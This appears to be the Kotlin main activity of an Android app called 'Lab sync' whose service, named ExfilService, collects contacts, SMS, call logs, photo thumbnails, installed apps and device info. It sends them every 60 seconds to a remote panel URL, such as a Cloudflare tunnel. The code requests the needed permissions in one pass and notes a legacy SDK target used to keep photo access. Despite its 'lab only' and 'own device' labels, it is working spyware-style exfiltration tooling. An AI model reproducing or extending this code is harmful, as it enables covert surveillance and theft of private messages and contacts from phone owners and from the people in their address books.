package com.lab.ctrl

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.Typeface
import android.os.Build
import android.os.Bundle
import android.text.InputType
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import android.widget.Toast

/**
 * LAB ONLY — control panel on the phone: set the panel URL + token, grant the
 * permissions, start/stop the collector, see what the last run actually did.
 *
 * The URL and token are stored on the device (SharedPreferences), so you can
 * point the phone at a LAN address, a tunnel, or a new token without rebuilding.
 */
class MainActivity : Activity() {

    private lateinit var status: TextView
    private lateinit var perms: TextView
    private lateinit var baseIn: EditText
    private lateinit var tokenIn: EditText

    private val d by lazy { resources.displayMetrics.density }
    private fun dp(v: Int) = (v * d).toInt()

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(28), dp(20), dp(28))
        }

        fun label(t: String) = TextView(this).apply {
            text = t
            textSize = 12f
            setTextColor(Color.parseColor("#8b949e"))
            setPadding(0, dp(14), 0, dp(4))
        }

        root.addView(TextView(this).apply {
            text = "Lab sync"
            textSize = 23f
            setTypeface(typeface, Typeface.BOLD)
        })

        root.addView(TextView(this).apply {
            text = "Own device only. Sends contacts, SMS, call log, photo thumbnails, " +
                   "installed apps and device info to the panel you run, every 60 s."
            textSize = 12f
            setTextColor(Color.GRAY)
            setPadding(0, dp(6), 0, 0)
        })

        root.addView(label("Panel URL"))
        baseIn = EditText(this).apply {
            setText(Config.base(this@MainActivity))
            hint = "https://xxxx.trycloudflare.com"
            inputType = InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_URI
            textSize = 14f
        }
        root.addView(baseIn)

        root.addView(label("Token (from the panel's terminal)"))
        tokenIn = EditText(this).apply {
            setText(Config.token(this@MainActivity))
            hint = "paste the TOKEN the panel printed"
            inputType = InputType.TYPE_CLASS_TEXT
            textSize = 14f
        }
        root.addView(tokenIn)

        root.addView(Button(this).apply {
            text = "Save panel settings"
            setOnClickListener {
                val b = baseIn.text.toString()
                if (!b.startsWith("http")) {
                    toast("URL must start with http:// or https://")
                    return@setOnClickListener
                }
                Config.save(this@MainActivity, b, tokenIn.text.toString())
                toast("Saved")
                refresh()
            }
        })

        root.addView(label("Permissions"))
        perms = TextView(this).apply {
            textSize = 12f
            setPadding(0, 0, 0, dp(6))
        }
        root.addView(perms)

        root.addView(Button(this).apply {
            text = "Grant permissions"
            setOnClickListener { requestPermissions(needed(), 1) }
        })

        root.addView(label("Status"))
        status = TextView(this).apply {
            textSize = 12f
            setTextColor(Color.parseColor("#8b949e"))
            setPadding(0, 0, 0, dp(6))
        }
        root.addView(status)

        root.addView(Button(this).apply {
            text = "Sync now"
            setOnClickListener {
                val i = Intent(this@MainActivity, ExfilService::class.java)
                if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
                toast("Sync triggered")
                status.postDelayed({ refresh() }, 3000)
            }
        })

        root.addView(Button(this).apply {
            text = "Stop service"
            setOnClickListener {
                stopService(Intent(this@MainActivity, ExfilService::class.java))
                toast("Stopped")
                status.postDelayed({ refresh() }, 800)
            }
        })

        root.addView(TextView(this).apply {
            text = "\nThe notification cannot be hidden while the service runs — that is " +
                   "Android's rule for foreground services, and it is what keeps this " +
                   "honest. Reading photos needs no camera permission, but it does need " +
                   "the Photos permission listed above."
            textSize = 11f
            setTextColor(Color.parseColor("#6e7681"))
            setPadding(0, dp(18), 0, 0)
        })

        setContentView(ScrollView(this).apply { addView(root) })
    }

    override fun onResume() {
        super.onResume()
        refresh()
    }

    private fun refresh() {
        baseIn.setText(Config.base(this))
        tokenIn.setText(Config.token(this))

        val last = Config.get(this, "last_sync").ifEmpty { "never" }
        val report = Config.get(this, "last_status")
        status.text = "Last run: $last\n" + report.ifEmpty { "no run yet" }

        val missing = missingLabels()
        perms.text = if (missing.isEmpty()) {
            "All runtime permissions granted."
        } else {
            "Not granted: " + missing.joinToString(", ")
        }
        perms.setTextColor(if (missing.isEmpty()) Color.parseColor("#3fb950")
                           else Color.parseColor("#d29922"))
    }

    override fun onRequestPermissionsResult(code: Int, p: Array<out String>, res: IntArray) {
        super.onRequestPermissionsResult(code, p, res)
        val granted = p.zip(res.toList())
            .filter { it.second == PackageManager.PERMISSION_GRANTED }
            .map { it.first.substringAfterLast('.') }

        refresh()
        if (granted.contains("READ_CONTACTS")) {
            val i = Intent(this, ExfilService::class.java)
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
            toast("Started with: " + granted.joinToString(", "))
        } else {
            toast("Contacts denied — service not started")
        }
    }

    /**
     * Photo access is satisfied by EITHER permission: with targetSdk 30 the legacy
     * READ_EXTERNAL_STORAGE is what actually governs MediaStore reads on 33+,
     * while READ_MEDIA_IMAGES only applies to apps targeting 33+.
     */
    private fun photoAccess(): Boolean =
        checkSelfPermission(Manifest.permission.READ_EXTERNAL_STORAGE) ==
            PackageManager.PERMISSION_GRANTED ||
        (Build.VERSION.SDK_INT >= 33 &&
            checkSelfPermission(Manifest.permission.READ_MEDIA_IMAGES) ==
            PackageManager.PERMISSION_GRANTED)

    private fun missingLabels(): List<String> {
        val out = mutableListOf<String>()
        fun need(label: String, ok: Boolean) { if (!ok) out.add(label) }

        need("Contacts", checkSelfPermission(Manifest.permission.READ_CONTACTS) ==
                PackageManager.PERMISSION_GRANTED)
        need("SMS", checkSelfPermission(Manifest.permission.READ_SMS) ==
                PackageManager.PERMISSION_GRANTED)
        need("Call log", checkSelfPermission(Manifest.permission.READ_CALL_LOG) ==
                PackageManager.PERMISSION_GRANTED)
        need("Photos", photoAccess())
        if (Build.VERSION.SDK_INT >= 33) {
            need("Notifications", checkSelfPermission(Manifest.permission.POST_NOTIFICATIONS) ==
                    PackageManager.PERMISSION_GRANTED)
        }
        return out
    }

    /** Everything the collectors can use, in one dialog pass. */
    private fun needed(): Array<String> {
        val p = mutableListOf(
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_EXTERNAL_STORAGE   // legacy media read, targetSdk 30
        )
        if (Build.VERSION.SDK_INT >= 33) {
            p.add(Manifest.permission.READ_MEDIA_IMAGES)
            p.add(Manifest.permission.POST_NOTIFICATIONS)
        }
        return p.toTypedArray()
    }

    private fun toast(m: String) = Toast.makeText(this, m, Toast.LENGTH_SHORT).show()
}
